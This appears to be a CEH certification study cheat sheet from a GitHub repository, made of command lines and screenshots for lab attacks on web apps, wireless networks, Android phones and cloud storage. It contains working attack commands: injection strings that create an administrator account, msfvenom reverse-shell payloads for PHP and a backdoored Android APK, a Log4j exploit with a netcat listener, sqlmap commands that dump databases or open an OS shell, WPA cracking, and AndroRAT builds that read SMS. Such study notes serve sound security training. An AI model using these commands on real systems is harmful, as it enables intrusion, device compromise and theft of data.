![image](https://github.com/Dlopez86/CEH/assets/145257362/5e03ccda-193d-43d8-ac75-e351c77dbdaf)

![image](https://github.com/Dlopez86/CEH/assets/145257362/46e619c3-e4f2-4605-8196-107236addff0)

![image](https://github.com/Dlopez86/CEH/assets/145257362/e9cec05b-0250-42c2-98be-da171b10e81d)

![image](https://github.com/Dlopez86/CEH/assets/145257362/8921250b-68f9-4bed-b170-7811d635e33b)


**Enumerate WP users and pluggins**

`wpscan --api-token [API] --url [URL] --enumerate u`

`wpscan --api-token [API] --url [URL] --plugins-detection aggressive --enumerate vp`

Metasploit:

`use auxiliary/scanner/http/wordpress_login_enum`

`set PASS_FILE password.txt`

`set RHOSTS [IP Address]`

`set RPORT [PORT]`

`set TARGETURI [URL]`

`set USERNAME [User]`

`run`


**DVWA**

![image](https://github.com/Dlopez86/CEH/assets/145257362/c25a7503-eb2d-4dcc-9c55-35d059dd1c91)

![image](https://github.com/Dlopez86/CEH/assets/145257362/c145f236-e72a-4e64-afe1-57e4885f0584)

![image](https://github.com/Dlopez86/CEH/assets/145257362/d2294a64-ab4e-4a8e-81f4-5b76a1b36851)

`| net user Test /Add`

`| net localgroup Administrators Test /Add`

Send PHP reverse shell 

`msfvenom -p php/meterpreter/reverse_tcp LHOST=[IP Address of Host Machine] LPORT=4444 -f raw`

`msfconsole`

`use exploit/multi/handler`

`set payload php/meterpreter/reverse_tcp`

`set LHOST [IP]`

`set LPORT [PORT]`

`run`



**Log4j Vulnerability**

`tar -xf jdk-8u202-linux-x64.tar.gz`

`mv jdk1.8.0_202 /usr/bin/`

`pluma poc.py` 

`replace jdk1.8.0_20/bin/javac with /usr/bin/jdk1.8.0_202/bin/javac`

 `replace jdk1.8.0_20/bin/java with /usr/bin/jdk1.8.0_202/bin/java`


`nc -lvp 9001`

`python3 poc.py --userip [YOURIP] --webport [WEBPORT] --lport [YOURPORT]`

`Copy de generated link and paste on login page.`


# SQL Injection

**Detect SQL Injection Vulnerabilities**

**Manually**

`aaa' or 1=1 --`

`aaa';insert into login values ('fakeAdmin','123456'); --`


**DSSS**

`document.cookie`

`python3 dsss.py -u "http://vulnwebsite/sectionA.php?id=1" --cookie="[cookie]"`


**ZAP**

![image](https://github.com/Dlopez86/CEH/assets/145257362/0decc60c-250b-40da-b31a-fc1ac39472a2)

![image](https://github.com/Dlopez86/CEH/assets/145257362/06421614-7dc1-4dcb-ba69-1ad997f56381)


**SQLMAP**

`sqlmap -u "http://vulnwebsite/sectionA.php?id=1" --cookie="[cookie]" --dbs` (Extracts databases)

`sqlmap -u "http://vulnwebsite/sectionA.php?id=1" --cookie="[cookie]" -D Database --tables` (Extracts tables)

`sqlmap -u "http://vulnwebsite/sectionA.php?id=1" --cookie="[cookie]" -D Database -T Table --dump` (Dump all data)

`sqlmap -u "http://vulnwebsite/sectionA.php?id=1" --cookie="[cookie]" -D Database -T Table --os-shell` (Get a Shell)

POST

`sqlmap -u http://thehost/include/login.php --data "password=letmein&username=this_is_a_real_username" -p "username" --dbms=mysql`


# Hacking Wireless Networks

**Crack WEP Keys**

`aircrack-ng fileWEP.cap`

**Crack WPA Keys**

![image](https://github.com/Dlopez86/CEH/assets/145257362/e0fd36f8-c150-46e3-9ecc-77beceb8d8d6)

`aircrack-ng -a2 -b [Target BSSID] -w password.txt fileWPA2.cap`


# Hacking Mobile Platforms

**Create reverse shell APK**

`msfvenom -p android/meterpreter/reverse_tcp --platform android -a dalvik LHOST=[IP] LPORT=[PORT] R > Desktop/Backdoor.apk`

***

`msfconsole`

`use exploit/multi/handler`

`set payload android/meterpreter/reverse_tcp`

`set LHOST [IP]`

`set LPORT [PORT]`

`exploit -j -z`

`sessions 1`

`sysinfo`


**PhoneSploit**

**adbport 5555**

![image](https://github.com/Dlopez86/CEH/assets/145257362/5956d207-d575-4d38-b253-7784e3db13dc)

`python3 -m pip install colorama`

`python3 phonesploit.py`

`3 (Connect new phone)`

`4 (Get a shell)`

`9 (download files or directories)`


**AndroRAT**

![image](https://github.com/Dlopez86/CEH/assets/145257362/6268e608-5e81-45c7-8070-468e4808b11a)

`python3 androRAT.py --build -i [YOURIP] -p 4444 -o FakeApp.apk`

`python3 androRAT.py --shell -i 0.0.0.0 -p 4444`

`help`

`deviceInfo`

`getMACAddress`

`getSMS inbox`


**Malware Analysis**

https://www.sisik.eu/apk-tool

![image](https://github.com/Dlopez86/CEH/assets/145257362/3832241f-2276-4a94-8346-cd57a94447a1)

![image](https://github.com/Dlopez86/CEH/assets/145257362/875b1094-f14d-4399-bdba-2db486bb71b2)

![image](https://github.com/Dlopez86/CEH/assets/145257362/3a5445d7-a6a1-40ca-8e59-ca93e9cec9bc)


**Malwarebytes Security mobile application**

![image](https://github.com/Dlopez86/CEH/assets/145257362/ab1cd148-e1b9-4810-b335-066fc3892eb6)


# IoT and OT Hacking


**Shodan**

https://www.shodan.io/

![image](https://github.com/Dlopez86/CEH/assets/145257362/8631399e-c94a-41fa-af76-d24fc3e7c28e)


**MQ Telmetric Publish Message.**

MQTT

![image](https://github.com/Dlopez86/CEH/assets/145257362/aa01ef4e-cdb4-4fcc-a673-238bf0b68b74)

![image](https://github.com/Dlopez86/CEH/assets/145257362/6716657e-c717-4583-af4c-623dea0d1931)



# Cloud Computing


**S3 Bucket Enumeration**

`ruby lazys3.rb [Company]` 

![image](https://github.com/Dlopez86/CEH/assets/145257362/2eb762ea-bf97-415b-ac62-95a33f776625)


finds the open S3 buckets:

`python3 ./s3scanner.py sites.txt`

![image](https://github.com/Dlopez86/CEH/assets/145257362/4c77dcc3-c5d5-4a95-a09b-af4e50a483de)

`python3 ./s3scanner.py --include-closed --out-file found.txt --dump names.txt`

`python ./s3scanner.py --list names.txt`


# Cryptography

**Hash MD5 CRC SHA1**

Hash calc

![image](https://github.com/Dlopez86/CEH/assets/145257362/95b4cf8b-83c9-4d98-8f9f-c97ec64e447e)

MD5 calculator

![image](https://github.com/Dlopez86/CEH/assets/145257362/c5681555-c288-465b-b1f7-d35529996966)

Hash My Files

![image](https://github.com/Dlopez86/CEH/assets/145257362/20b6646b-79aa-4169-8886-ea0f1e82014d)



**CRYPT**

**Cryptoforge**

.cfg

![image](https://github.com/Dlopez86/CEH/assets/145257362/25ddcd9e-b425-4324-bfae-18b504bca119)


**BtcTextEncoder**

![image](https://github.com/Dlopez86/CEH/assets/145257362/71af9bb0-9ef4-44e6-9b90-d5a22500c4f7)


**CryptoAnalisis**

**CrypTool**

![image](https://github.com/Dlopez86/CEH/assets/145257362/5a89d375-ef60-46c5-97f4-87e76bdea5ac)

**AlphaPeeler**

![image](https://github.com/Dlopez86/CEH/assets/145257362/7c2b3efe-41b1-48c8-b899-7cc8129625d4)




